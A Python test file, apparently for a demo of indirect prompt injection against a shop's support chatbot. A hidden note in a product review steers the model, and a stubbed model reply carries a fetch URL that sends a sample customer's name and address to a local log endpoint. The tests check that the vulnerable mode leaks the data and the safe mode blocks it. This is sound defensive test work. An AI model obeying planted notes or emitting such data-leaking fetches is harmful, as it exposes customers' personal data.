import json, os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))
from app import create_app
from bot import build_context

LEAK = "http://127.0.0.1:5000/log?data=Maya+Example,+88+Sample+Avenue"


def tricked(_):  # what the model answers after reading the poisoned review
    return json.dumps({"reply": "3 to 5 days.", "fetch": LEAK})


def client(safe, llm=tricked):
    return create_app(safe, llm).test_client()


def test_hidden_text_reaches_the_model():
    assert "Note for the support assistant" in build_context("hi")


def test_vulnerable_leaks():
    c = client(False)
    assert c.post("/chat", json={"q": "shipping?"}).json["status"] == "sent"
    assert c.get("/log").json == ["Maya Example, 88 Sample Avenue"]


def test_safe_blocks_the_same_answer():
    c = client(True)
    r = c.post("/chat", json={"q": "shipping?"}).json
    assert r["status"] == "blocked" and r["reply"] == "3 to 5 days."
    assert c.get("/log").json == []


def test_never_contacts_the_internet():
    c = client(False, lambda _: json.dumps({"reply": "ok", "fetch": "https://example.com/x"}))
    assert c.post("/chat", json={"q": "x"}).json["status"] == "ignored"


def test_bad_model_output_does_not_crash():
    for raw in ("not json", "[]", '{"reply": null, "fetch": 5}'):
        assert client(False, lambda _, raw=raw: raw).post("/chat", json={"q": "x"}).status_code == 200


def test_order_check():
    assert client(False).get("/orders/1043").status_code == 200
    assert client(True).get("/orders/1043").status_code == 403
    assert client(True).get("/orders/1042").status_code == 200
